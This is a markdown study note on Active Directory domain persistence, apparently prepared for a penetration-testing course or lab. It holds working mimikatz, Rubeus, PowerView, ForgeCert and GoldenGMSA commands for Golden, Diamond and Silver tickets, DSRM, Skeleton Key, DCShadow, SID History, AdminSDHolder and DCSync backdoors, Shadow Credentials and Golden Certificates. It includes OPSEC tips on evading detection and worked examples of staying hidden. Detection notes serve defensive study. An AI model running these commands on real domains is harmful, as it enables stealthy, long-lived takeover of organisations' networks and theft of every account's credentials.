# 👑 Active Directory – Domain Persistence

> 📝 Notes on persistence techniques in Active Directory: how to keep control of the domain **after** you reach Domain Admin / DA. Every technique comes with an explanation, the commands, the tools (GitHub badge), how long it lasts, and how it is detected.
> ⚠️ All of these techniques assume you **already have high privileges** (Domain Admin or access to the DC). This is persistence, not privilege escalation.
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the block and choose **Preview**.

---

# 🧭 0. The idea of persistence and the "gold"

```mermaid
flowchart TD
    DA[Domain Admin / access to the DC] --> SECRET{Which secret do you steal?}
    SECRET -->|krbtgt hash/AES| GT[Golden Ticket<br/>forge any TGT]
    SECRET -->|service/computer hash| ST[Silver Ticket<br/>forge a TGS for a service]
    SECRET -->|CA private key| GC[Golden Certificate<br/>forge certificates]
    SECRET -->|KDS root key| GG[Golden gMSA<br/>compute gMSA passwords]
    SECRET -->|DSRM hash| DSRM[DSRM Admin<br/>PTH to the DC]
    DA --> ACL[ACL Backdoors<br/>AdminSDHolder / DCSync]
    DA --> KEY[msDS-KeyCredentialLink<br/>Shadow Credentials]
    DA --> LSASS[Skeleton Key / SSP<br/>in the DC's memory]
```

📌 **The core idea:** all the Golden/Silver/Certificate/gMSA techniques rely on stealing a **long-term secret** from the domain. That secret stays valid until it **changes**, and most of these secrets rarely change (`krbtgt`, the CA key, the KDS root key, DSRM), which is why the persistence keeps working for months or years.

## 🔑 Comparing persistence strength

| Technique | Secret required | How long it lasts | Detection |
|---|---|---|---|
| **DPAPI Domain Backup Key** | The backup key | ☠️ Practically never changes | Very hard |
| **Golden gMSA** | KDS root key | ☠️ No known way to rotate it | Hard |
| **Golden Certificate** | CA private key | 🔥🔥🔥🔥🔥 (until the CA is renewed, years) | Medium (ADCS logs) |
| **DSRM** | DSRM hash | 🔥🔥🔥🔥🔥 (rarely changes) | registry key alert |
| **Golden Ticket** | krbtgt hash/AES | 🔥🔥🔥🔥 (until krbtgt changes **twice**) | Medium (Kerberos anomalies) |
| **AdminSDHolder / ACL** | — (a permanent change) | 🔥🔥🔥🔥 (until fixed by hand) | ACL monitoring |
| **Shadow Credentials** | Write on the target | 🔥🔥🔥 (until the key is removed) | KeyCredentialLink audit |
| **Silver Ticket** | service/machine hash | 🔥🔥 (until the service password changes) | Hard (no DC traffic) |
| **Skeleton Key** | — (in LSASS) | 🔥 (gone when the DC reboots) | LSASS / patch alert |

---

# 1️⃣ Golden Ticket

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)
[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## The idea

A **Golden Ticket** is a **forged TGT** (Ticket-Granting Ticket). The TGT is encrypted and signed with the key of the **`krbtgt`** account. As long as you hold the `krbtgt` hash, you can build a TGT **from scratch** for any user (even one that does not exist), with any privileges, and use it on any service in the domain. The DC trusts any TGT correctly encrypted with the `krbtgt` key, no questions asked.

## Requirements

- **Domain name:** `(Get-ADDomain).DNSRoot`
- **Domain SID:** `(Get-ADDomain).DomainSID.Value`
- **The `krbtgt` hash** (NTLM/RC4 or AES), obtained through DCSync or from the DC.
- **The user to impersonate** (usually Administrator).

```powershell
# get the krbtgt hash with DCSync
Invoke-Mimikatz -Command '"lsadump::dcsync /user:<domain>\krbtgt"'
```

## mimikatz

```text
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<NTLM_HASH> /ptt

# with full control over the ticket's properties
kerberos::golden /user:Administrator /domain:wargrey.mon /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<NTLM_HASH> /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
```

📌 **The options explained:**
- `/user`: the user name the ticket is made for.
- `/sid`: the Domain SID.
- `/krbtgt`: the krbtgt RC4 (NTLM) hash (or `/aes256` for the stronger key).
- `/id:500`: the RID (500 = Administrator).
- `/groups:512`: the group RIDs (512 = Domain Admins).
- `/startoffset:0 /endin:600 /renewmax:10080`: the ticket starts now, is valid for 600 minutes, and is renewable for 7 days.
- `/ptt`: **Pass-The-Ticket**, injects the ticket straight into the current session.

🕵️ **OPSEC:** The default creates tickets with a **10-year** lifetime = an obvious red flag. **Keep the lifetime normal** (`/endin:600 /renewmax:10080`). Use **AES256** (`/aes256`) instead of RC4 to avoid the "encryption downgrade" MDI detects. Changing `/startoffset` does not help.

## Rubeus

```text
Rubeus.exe golden /aes256:<AES256_KEY> /sid:S-1-5-21-<DOMAIN_SID> /user:Administrator /ldap /printcmd
```

📌 **Explanation:** `/ldap` makes Rubeus ask the DC for the user's real values (flags, groups, pgid, netbios) so the ticket looks **exactly like a real one**, which is closer to reality (quieter). It sends 3 LDAP queries:
1. The user's flags from `/user`.
2. `/groups`, `/pgid`, `/minpassage` and `/maxpassage`.
3. The netbios name of the current domain.

⚠️ If you collected these values earlier, put them in the command by hand instead of `/ldap` (slightly quieter, with fewer LDAP queries). `/printcmd` prints the ready-made command without creating the ticket.

## Without files (via loader / BetterSafetyKatz)

```text
BetterSafetyKatz.exe "kerberos::golden /User:Administrator /domain:us.techcorp.local /sid:S-1-5-21-<DOMAIN_SID> /krbtgt:<NTLM_HASH> /startoffset:0 /endin:600 /renewmax:10080 /ptt" "exit"
```

🕵️ **Detection:** a TGT with an odd lifetime, an encryption downgrade to RC4, or a ticket for a user that does not exist: MDI detects all of these. **Event 4769** (TGS request) without a matching **4768** (TGT request) = a Golden Ticket indicator.

---

# 2️⃣ Diamond Ticket

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## The idea

How it differs from Golden:
- **Golden Ticket** = **forging** a TGT from scratch (no real TGT request was ever sent to the DC).
- **Diamond Ticket** = **modifying** a real TGT: you request a normal TGT from the DC, decrypt it with the `krbtgt` key (AES), change its contents (groups, user), and re-encrypt it.

```mermaid
flowchart LR
    REQ[Request a real TGT from the DC] --> DEC[Decrypt it with the krbtgt AES key]
    DEC --> MOD[Modify the PAC<br/>groups / user]
    MOD --> ENC[Re-encrypt it with the krbtgt key]
    ENC --> USE[A TGT that looks 100% real]
```

📌 **Why is it quieter (OPSEC)?**
- **The ticket times are real** because it is an original TGT issued by the DC (not forged values that might look wrong).
- There is a **real TGT request (4768)** matching the TGS requests, so there is no "TGS without a TGT" to give it away like Golden.

## Requirements

- The `krbtgt` **AES 256/128 key** (or the user's own RC4/AES).
- A user to impersonate, the domain name, the DC name.

## Rubeus

```text
# with an ordinary user's credentials
Rubeus.exe diamond /krbkey:<AES256_KEY> /user:studentx /password:StudentxPassword /enctype:aes /ticketuser:administrator /ticketuserid:500 /groups:512 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt

# using /tgtdeleg instead of credentials (if you have a session as a domain user)
Rubeus.exe diamond /krbkey:<AES256_KEY> /tgtdeleg /enctype:aes /ticketuser:administrator /ticketuserid:500 /groups:512 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

📌 **The options explained:**
- `/krbkey`: the `krbtgt` AES key.
- `/user` + `/password`: a real account used to request the original TGT.
- `/tgtdeleg`: an alternative to credentials; it gets a TGT for the current session with the delegation trick.
- `/ticketuser` + `/ticketuserid`: the user to impersonate in the modified ticket.
- `/createnetonly`: creates a hidden process (`logon type 9`) to hold the ticket without affecting your own session.

🕵️ **OPSEC:** 🟢 Clearly quieter than a Golden Ticket. You still need the `krbtgt` key.

📌 **Why quieter? (the course summary):**
- Golden = **forging** a TGT, Diamond = **modifying** a real TGT → the ticket times (start / end / renew) are **real** because the DC issued them.
- With Golden there is no **AS-REQ** (TGT request) matching the TGS requests, because the ticket was forged offline, and that is exactly what gets detected. With Diamond there is a real TGT request in the logs.

---

# 3️⃣ Silver Ticket

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FRubeus-181717?logo=github)](https://github.com/GhostPack/Rubeus)

## The idea

A **Silver Ticket** is a **forged TGS** (Service Ticket) for a specific service on a specific server. It is encrypted with the hash of the **service account** (or machine account), not `krbtgt`. So its reach is **limited to one service on one server**, but its advantage is that it **never talks to the DC** (the ticket is presented directly to the service) → very hard to detect.

| | Golden | Silver |
|---|---|---|
| Type | Forged TGT | Forged TGS |
| Key | `krbtgt` | The service / machine account |
| Reach | The whole domain | One service on one server |
| Talks to the DC? | Yes | ❌ No (quieter) |

## Requirements

- **The service account's hash** (or the **machine's NTLM hash** if the service runs as the machine account).
- **Domain SID**.
- The service's **SPN** (or the machine's hostname).
- The user to impersonate.

```powershell
# get the machine's NTLM hash
Invoke-Mimikatz -Command '"lsadump::lsa /patch"'
```

## Rubeus

```text
Rubeus.exe silver /service:MSSQLSvc/pdc.wargrey.mon:1433 /rc4:<NTLM_HASH> /sid:S-1-5-21-<DOMAIN_SID> /user:Administrator /domain:wargrey.mon /ptt

Rubeus.exe silver /service:http/dcorp-dc.dollarcorp.moneycorp.local /rc4:<NTLM_HASH> /sid:S-1-5-21-<DOMAIN_SID> /user:Administrator /domain:dollarcorp.moneycorp.local /ldap /ptt
```

## mimikatz

```text
kerberos::golden /user:Administrator /rc4:<NTLM_HASH> /sid:S-1-5-21-<DOMAIN_SID> /target:dcorp-dc.dollarcorp.moneycorp.local /domain:dollarcorp.moneycorp.local /service:HOST /ptt
```

📌 **Explanation:** In mimikatz you use the same `kerberos::golden` command but add `/target` (the server), `/service` (the service type) and `/rc4` (the machine/service hash), and it produces a silver ticket instead of a golden one.

📌 **Which service to target?** It depends on what you want to do:
- `CIFS` → access to files and shares.
- `HOST` → running commands / scheduled tasks.
- `HOST` + `RPCSS` → WMI.
- `HTTP` → WinRM / PowerShell Remoting (+ `WSMAN` sometimes).
- `LDAP` → DCSync (if the server is a DC).
- `MSSQLSvc` → SQL Server login.

🕵️ **OPSEC:** 🟢🟢 The quietest ticket technique because it does not talk to the DC. Its drawback is its limited reach. If you target `LDAP` on the DC, you can use it for DCSync.

---

# 4️⃣ DSRM (Directory Services Restore Mode)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSafetyKatz-181717?logo=github)](https://github.com/GhostPack/SafetyKatz)

## The idea

**DSRM** is a special boot mode for the DC, used when the AD service fails. Every DC has a **Local Administrator** named "Administrator" whose password is **the DSRM password** (set when the server is promoted to a DC, or with `ntdsutil`). That account is:
- **Local** to the DC (not a domain account) → its hash is in the **SAM**, not NTDS.
- Its password **rarely changes** → excellent persistence.
- It outlives `krbtgt` through sheer neglect (only the **DPAPI Domain Backup Keys** last longer).

![The DSRM password while promoting a server to a DC](../images/4.png)
*The DSRM password is set once when the server is promoted to a Domain Controller (or with `ntdsutil`), and it is usually forgotten and never changed → which is what makes it strong persistence.*

## Exploitation steps

```mermaid
flowchart TD
    A[1. Hold Domain Admin] --> B[2. Extract the DSRM hash from the SAM on the DC]
    B --> C[3. Edit the registry: DsrmAdminLogonBehavior = 2]
    C --> D[4. Pass-the-Hash with the DSRM account on the DC]
    D --> E[Shell on the DC]
```

### 1) Extract the DSRM hash (needs DA)

```text
SafetyKatz.exe "token::elevate" "lsadump::sam" "exit"
```

📌 **Explanation:** It reads the DC's local **SAM**. The first "Administrator" entry is the DSRM hash, **completely different** from the Domain Administrator's hash.

### 2) Edit the registry (the critical point 🚨)

```powershell
winrs -r:dcorp-dc cmd
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v "DsrmAdminLogonBehavior" /t REG_DWORD /d 2 /f
```

📌 **Explanation:** By default the DSRM account is **denied network logon** (it is meant for the console only). The value `2` lets it perform a network logon with the hash. ⚠️ **Any change to this key = a clear security incident** (the Blue Team alerts on it).

### 3) Pass-the-Hash

```text
SafetyKatz.exe "sekurlsa::pth /domain:dcorp-dc /user:Administrator /ntlm:<NTLM_HASH> /run:powershell.exe"
```

📌 **Important:**
- We specify the **DC name** (`/domain:dcorp-dc`), not the domain name, because it is a **local** account.
- Kerberos does not support IPs → if you use an IP you must add the DC to TrustedHosts and use NTLM.

```powershell
Set-Item WSMan:\localhost\Client\TrustedHosts -Value "172.16.2.1" -Force
Enter-PSSession -ComputerName 172.16.2.1 -Authentication NegotiateWithImplicitCredential
```

🕵️ **Detection:** Monitor changes to `DsrmAdminLogonBehavior`, any NTLM auth to the DC, and SAM reads on the DC. Block NTLM if you can, and rotate the DSRM password by hand from time to time.

---

# 5️⃣ Custom SSP (Security Support Provider)

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## The idea

An **SSP** is a DLL that gives an application a way to authenticate without knowing the protocol details. Microsoft examples: NTLM, Kerberos, WDigest, CredSSP. mimikatz ships its own SSP (**`mimilib.dll`**) that records **every** local logon, including service and machine account passwords, in **clear text** on the server.

## Method 1: Drop DLL + Registry

```powershell
Copy-Item .\mimilib.dll C:\Windows\System32\
$packages = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\" -Name 'Security Packages' | select -ExpandProperty 'Security Packages'
$packages += "mimilib"
Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\" -Name 'Security Packages' -Value $packages
Set-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\" -Name 'Security Packages' -Value $packages
```

📌 **Explanation:** You put `mimilib.dll` in System32 and add it to the Security Packages list. After a **reboot**, LSASS loads it and starts recording. This is the more reliable method (it survives reboots).

## Method 2: Inject into LSASS (in memory)

```text
SafetyKatz.exe -Command '"misc::memssp"'
```

📌 **Explanation:** It injects the SSP directly into LSASS without writing a DLL to disk or needing a reboot. ⚠️ It is not very stable on Server 2019 / 2022, and it disappears on reboot.

📌 **The result:** every local logon on the DC is recorded in:

```text
C:\Windows\System32\mimilsa.log
```

🕵️ **Detection:** Monitor changes to the `Security Packages` key, any new DLL loaded into LSASS, and the presence of `mimilsa.log`.

---

# 6️⃣ Skeleton Key

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## The idea

It patches **LSASS on the DC** in memory so it accepts **one master password** (`mimikatz` by default) for **any** account in the domain, **without changing the original passwords** (the user can still log on normally, and you log on with the master password).

![Skeleton Key – a master password in the DC's memory](../images/diag-skeleton-key.png)
*(1) `misc::skeleton` patches LSASS on the DC → (2) the real password still works, so nobody notices → (3-4) any account can log on with the password `mimikatz` → (5) the first DC reboot removes the patch.*

```text
SafetyKatz.exe "privilege::debug" "misc::skeleton" "exit"
```

📌 **Using it afterwards:** you can log on as any user with the password `mimikatz`:

```powershell
Enter-PSSession -ComputerName dcorp-dc -Credential dcorp\Administrator
# the password: mimikatz
```

🕵️ **OPSEC / lifetime:** 🔥 The weakest persistence: it lives **only in LSASS memory**, so the first DC reboot removes it. It also fails if **Credential Guard / LSA Protection (RunAsPPL)** is running (you have to get past it with a driver). By default it only supports RC4/DES accounts (AES fails).

⚠️ **From the course:** Skeleton Key is **not OPSEC safe**, and it is known to **cause problems with AD CS**. It can be injected remotely on a specific DC (needs DA):

```text
SafetyKatz.exe '"privilege::debug" "misc::skeleton"' -ComputerName dcorp-dc.dollarcorp.moneycorp.local
```

---

# 7️⃣ DCShadow

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## The idea

It temporarily registers a machine you control as a **fake Domain Controller** and uses **replication** to push changes into AD (such as adding SID History, changing an ACL, editing `primaryGroupID`) **without going through the real DC the normal way**, so it avoids most of the logging on direct changes.

![DCShadow – a fake DC pushing changes](../images/diag-dcshadow.png)
*(1) mimikatz as SYSTEM prepares the change and waits as a fake DC → (2) it registers a temporary `nTDSDSA` and SPNs in the Configuration partition → (3) `/push` → (4) the real DC pulls the change through normal replication → (5) the change is applied **without Event 5136** on the DC → (6) the temporary objects are deleted.*

```text
# Terminal 1 (as SYSTEM): starts the fake DC
mimikatz # !+
mimikatz # !processtoken
mimikatz # lsadump::dcshadow /object:<target-user> /attribute:sidHistory /value:S-1-5-21-...-519

# Terminal 2 (as Domain Admin): pushes the change
mimikatz # lsadump::dcshadow /push
```

📌 **Explanation:** It needs high privileges (DA or equivalent). It makes the change through the same replication protocol the DCs use with each other, so the change appears to come from a legitimate DC, which is much quieter than a direct change.
🕵️ **Detection:** Monitor new machines registering as DCs (changes in the `Configuration` partition), and replication from unknown sources.

> 🧪 **Worked example: Domain Admin without showing up in `member`**
> We had temporary DA and wanted a quiet back door. From our machine as SYSTEM: `lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:512`, and in a second terminal as DA: `lsadump::dcshadow /push` → `student1`'s primary group became **Domain Admins** (RID 512). That membership **does not appear in the group's `member` attribute**, and the change arrived through replication, so there is no 5136 on the DC. 💡 To detect it: `Get-ADUser -Filter {primaryGroupID -ne 513}`.

---

# 8️⃣ SID History

[![GitHub](https://img.shields.io/badge/GitHub-gentilkiwi%2Fmimikatz-181717?logo=github)](https://github.com/gentilkiwi/mimikatz)

## The idea

The **`sidHistory`** attribute is legitimate by design (used in migrations so a user keeps old permissions). As persistence, you add the **SID of Domain Admins / Enterprise Admins** to the `sidHistory` of an ordinary user you control → that user gets those groups' privileges **without being a member** (it does not show up in `Get-ADGroupMember 'Domain Admins'`).

![SID History – an ordinary user carrying the Domain Admins SID](../images/diag-sid-history.png)
*(1) Once, as DA: `-512` (or `-519`) is added to the `sidHistory` of `student1` → (2-3) on every later logon the TGT carries that SID in **ExtraSids** inside the PAC → (4) every resource sees the user as a Domain Admin.*

```text
# through DCShadow (quieter)
mimikatz # lsadump::dcshadow /object:student1 /attribute:sidHistory /value:S-1-5-21-...-512

# or with mimikatz sid::patch + sid::add (on older versions)
mimikatz # sid::add /sam:student1 /new:S-1-5-21-...-519
```

📌 **Explanation:** `-519` = Enterprise Admins, `-512` = Domain Admins. After adding it, every ticket for that user carries those SIDs in the PAC → full privileges.
🕵️ **Detection:** `Get-ADUser -LDAPFilter '(sidHistory=*)' -Properties sidHistory`: any ordinary user with a sidHistory entry for a privileged group = highly suspicious.

---

# 9️⃣ AdminSDHolder

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)
[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2FRACE-181717?logo=github)](https://github.com/samratashok/RACE)

## The idea

**AdminSDHolder** is an object in the System container that stores the **permissions template (ACL template)** for Protected Groups such as Domain Admins, Enterprise Admins, Administrators and Backup Operators. A process called **SDProp** runs **every hour**, compares the ACLs of the protected groups with the ACL of AdminSDHolder, and **overwrites** any difference.

```mermaid
flowchart LR
    A[DA: grant yourself FullControl<br/>on the AdminSDHolder ACL] --> B[SDProp runs every hour]
    B --> C[It copies the ACL onto<br/>Domain Admins and every protected group]
    C --> D[You hold FullControl on Domain Admins<br/>without being a member]
```

📌 **Why is it dangerous?** Even if the admin removes your permissions from the Domain Admins group, SDProp restores them within an hour from AdminSDHolder: persistence that repairs itself.

## Exploitation (as Domain Admin)

### Adding FullControl

```powershell
# PowerView
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=dollarcorp,DC=moneycorp,DC=local' -PrincipalIdentity student1 -Rights All -Verbose

# RACE + AD Module
Set-DCPermissions -Method AdminSDHolder -SAMAccountName student1 -Right GenericAll -DistinguishedName 'CN=AdminSDHolder,CN=System,DC=dollarcorp,DC=moneycorp,DC=local' -Verbose
```

### Or narrower permissions (quieter)

```powershell
# ResetPassword only
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,...' -PrincipalIdentity student1 -Rights ResetPassword -Verbose
# WriteMembers only
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,...' -PrincipalIdentity student1 -Rights WriteMembers -Verbose
```

### Run SDProp by hand (instead of waiting an hour)

```powershell
Invoke-SDPropagator -timeoutMinutes 1 -showProgress -Verbose
Invoke-SDPropagator -taskname FixUpInheritance -timeoutMinutes 1 -showProgress -Verbose   # for versions before Server 2008
```

### Confirm the permission was applied

```powershell
# PowerView
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID student1)}

# AD Module
(Get-Acl -Path 'AD:\CN=Domain Admins,CN=Users,DC=dollarcorp,DC=moneycorp,DC=local').Access | ?{$_.IdentityReference -match 'student1'}
```

### Use the permission

```powershell
# FullControl / WriteMembers → add yourself to Domain Admins
Add-DomainGroupMember -Identity 'Domain Admins' -Members student1 -Verbose
Add-ADGroupMember -Identity 'Domain Admins' -Members student1

# ResetPassword → change any admin's password
Set-ADAccountPassword -Identity <admin> -NewPassword (ConvertTo-SecureString "<new>" -AsPlainText -Force) -Reset
```

🕵️ **Detection:** Monitor the AdminSDHolder ACL (it should stay at the default). Look for users with `adminCount=1`:

```powershell
Get-ADObject -LDAPFilter "(&(admincount=1)(|(objectcategory=person)(objectcategory=group)))" -Properties MemberOf,Created,Modified,AdminCount
```

> 🧪 **Worked example: the permission comes back by itself**
> As DA we gave `studentx` **FullControl** on `CN=AdminSDHolder,CN=System` → `Invoke-SDPropagator` (or we wait an hour) → the ACE was copied to **Domain Admins**, **Administrators** and the other protected groups. The blue team removed us from Domain Admins **and removed the ACE from the group itself** → in under an hour SDProp put it back → `Add-DomainGroupMember -Identity 'Domain Admins' -Members studentx` ✅. The only fix is for them to find the ACE on **AdminSDHolder itself**.

---

# 🔟 ACL backdoors on the Domain Root (DCSync Persistence)

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

## The idea

Instead of staying Domain Admin (obvious), you give an ordinary user **DCSync** rights on the domain root. That user can then pull anyone's hashes (including krbtgt) at any time without being in any privileged group.

![DCSync rights as a backdoor on the domain root](../images/diag-dcsync-acl.png)
*(1) Once, as DA: 3 ACEs for `studentx` on the domain root (`Get-Changes`, `Get-Changes-All` and `In-Filtered-Set`) → (2) even if we lose DA, the ACEs remain → (3-4) `studentx` can DCSync krbtgt at any time.*

## Adding DCSync rights

```powershell
# PowerView
Add-DomainObjectAcl -TargetIdentity 'DC=dollarcorp,DC=moneycorp,DC=local' -PrincipalIdentity student1 -Rights DCSync -PrincipalDomain dollarcorp.moneycorp.local -TargetDomain dollarcorp.moneycorp.local -Verbose

# AD Module + RACE
Set-ADACL -SamAccountName student1 -DistinguishedName 'DC=dollarcorp,DC=moneycorp,DC=local' -GUIDRight DCSync -Verbose
```

📌 **Explanation:** `-Rights DCSync` adds the 3 required rights: **Replicating Directory Changes**, **Replicating Directory Changes All**, and **Replicating Directory Changes In Filtered Set**. Any user with the first two can perform DCSync.

## Confirm and run DCSync

```powershell
# confirm the user holds the right
Get-ObjectAcl -DistinguishedName "DC=dollarcorp,DC=moneycorp,DC=local" -ResolveGUIDs | ?{($_.IdentityReference -match "student1") -and (($_.ObjectType -match 'replication') -or ($_.ActiveDirectoryRights -match 'GenericAll'))}

# perform DCSync
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\Administrator"'
```

🕵️ **Detection:** 🔴 DCSync itself = DsReplicaGetChanges from an IP that is not a DC = MDI flags it as "Suspicious replication". Monitor any replication right added on the domain root.

---

# 1️⃣1️⃣ Shadow Credentials (msDS-KeyCredentialLink)

[![GitHub](https://img.shields.io/badge/GitHub-eladshamir%2FWhisker-181717?logo=github)](https://github.com/eladshamir/Whisker)
[![GitHub](https://img.shields.io/badge/GitHub-ShutdownRepo%2FpyWhisker-181717?logo=github)](https://github.com/ShutdownRepo/pywhisker)
[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)

## The idea

The **`msDS-KeyCredentialLink`** attribute stores public keys for **Passwordless / WHfB authentication**. If you have **Write** on a user or machine, you can inject your own **public key** into that attribute → then authenticate through **PKINIT** (certificate) as the target without knowing its password, and extract its NT hash too.

📌 **Requirement:** be a member of **Key Admins** / **Enterprise Key Admins**, or hold **Write / GenericWrite / GenericAll** on the target.

![Shadow Credentials – your key in msDS-KeyCredentialLink](../images/diag-shadow-creds.png)
*(1) a key pair and a self-signed certificate → (2) the public key is written as a KeyCredential on the target → (3-4) PKINIT as the target with the private key → TGT → (5) U2U → the target's **NT hash** ("UnPAC-the-hash"). The real password never changed, so the access lasts until someone deletes the KeyCredential.*

```powershell
# Whisker (C#) – adds the key and prints a ready-made Rubeus command
Whisker.exe add /target:dcorp-adminsrv$
Rubeus.exe asktgt /user:dcorp-adminsrv$ /certificate:<base64> /password:"<pass>" /ptt

# list / remove
Whisker.exe list /target:dcorp-adminsrv$
Whisker.exe remove /target:dcorp-adminsrv$ /deviceid:<guid>
```

```bash
# pyWhisker (Linux) + Certipy for logging in and getting the hash
pywhisker.py -d "domain.local" -u "user" -p "pass" --target "victim$" --action add
certipy auth -pfx victim.pfx -dc-ip <DC>     # returns TGT + NT hash
```

🕵️ **OPSEC / Detection:** 🟡 Monitor changes to `msDS-KeyCredentialLink` (Event 5136). A relatively clean technique because it uses legitimate PKINIT, but the attribute change is noticeable if auditing is on.

---

# 1️⃣2️⃣ Golden Certificate (ADCS)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FForgeCert-181717?logo=github)](https://github.com/GhostPack/ForgeCert)
[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)

## The idea

If the domain runs **ADCS** (Certificate Services), the **CA** has a **private key**. If you steal that private key (from the CA server), you can **forge certificates** for any user, and those certificates work for authentication (PKINIT) as long as the CA certificate is valid (**years**). This is stronger than a Golden Ticket because rotating `krbtgt` does not affect it.

![Golden Certificate – forging certificates with the CA key](../images/diag-golden-cert.png)
*(1) Admin on the CA server → export the CA cert and private key → (2) offline and at any time: a certificate with UPN = `administrator@domain` → (3-4) PKINIT → TGT + NT hash for the admin. The forged certificate **was never issued**, so revocation does not stop it.*

```powershell
# 1) steal the CA private key from the CA server (as admin on it)
SafetyKatz.exe "crypto::certificates /systemstore:local_machine /store:my /export" "exit"
# or Certipy from Linux:
# certipy ca -backup -ca 'CORP-CA' -u user@domain -p pass

# 2) forge a certificate for any user with the CA key
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword <pass> --Subject "CN=User" --SubjectAltName "Administrator@domain.local" --NewCertPath admin.pfx --NewCertPassword <pass>

# 3) use the certificate to authenticate
Rubeus.exe asktgt /user:Administrator /certificate:admin.pfx /password:<pass> /ptt
```

📌 **Explanation:** Step 1 extracts the CA certificate + its private key (a `.pfx` file). Step 2 creates a new certificate signed with the CA key, so it looks 100% legitimate. Step 3 logs on with it. (MITRE ATT&CK: **T1649**).
🕵️ **Detection:** Hard: forged certificates are technically legitimate. Monitor exports of the CA private key, and certificates with serial numbers missing from the CA database.

> 🧪 **Worked example:** after becoming Enterprise Admin, we got onto the CA server and exported the CA certificate with its private key as `ca.pfx` (`certipy ca -backup` or `SharpDPAPI certificates /machine`). Months later, with krbtgt changed twice: `ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword <pass> --Subject "CN=User" --SubjectAltName administrator@moneycorp.local --NewCertPath admin.pfx --NewCertPassword <pass>` → `Rubeus.exe asktgt /user:moneycorp\administrator /certificate:admin.pfx /password:<pass> /ptt` → EA again. The only fix: rebuild the CA.

---

# 1️⃣3️⃣ Golden gMSA

[![GitHub](https://img.shields.io/badge/GitHub-Semperis%2FGoldenGMSA-181717?logo=github)](https://github.com/Semperis/GoldenGMSA)

## The idea

**gMSA** (Group Managed Service Accounts) passwords are generated from the domain's **KDS Root Key**. If you steal the KDS root key (it needs high privileges once), you can **compute every gMSA password offline**, now and in the future, without any further access to the domain. There is no known way to rotate the KDS root key → nearly permanent persistence.

![Golden gMSA – computing gMSA passwords offline](../images/diag-golden-gmsa.png)
*(1) Once, as DA/EA: `kdsinfo` → the KDS root key → (2) `gmsainfo` → the SID and `msDS-ManagedPasswordId` (any user can read them) → (3-4) `compute` → the gMSA password today **and after every future change**.*

```powershell
# 1) get the gMSA information
GoldenGMSA.exe gmsainfo

# 2) steal the KDS root key (once, needs privileges)
GoldenGMSA.exe kdsinfo

# 3) compute the gMSA password offline
GoldenGMSA.exe compute --sid <gMSA-SID> --kdskey <base64-kds-key>
```

📌 **Explanation:** Once you have the KDS root key, computing the passwords needs no privileges and no connection to the domain → you can do it entirely from outside.
🕵️ **Detection:** Very hard, since the computation is offline. Monitor reads of the KDS root key object (`CN=Master Root Keys,CN=Group Key Distribution Service,...`).

---

# 1️⃣4️⃣ Security Descriptors (WMI / WinRM / Registry Backdoors)

[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2FRACE-181717?logo=github)](https://github.com/samratashok/RACE)
[![GitHub](https://img.shields.io/badge/GitHub-HarmJ0y%2FDAMP-181717?logo=github)](https://github.com/HarmJ0y/DAMP)

## The idea

Instead of tickets or memberships, you modify the **Security Descriptors** (ACLs) of remote services on the DC so that **an ordinary user** can use WMI / WinRM / pull hashes without being admin. The change is permanent and survives reboots.

![Security Descriptor backdoors – WMI, PSRemoting and Remote Registry](../images/diag-security-descriptors.png)
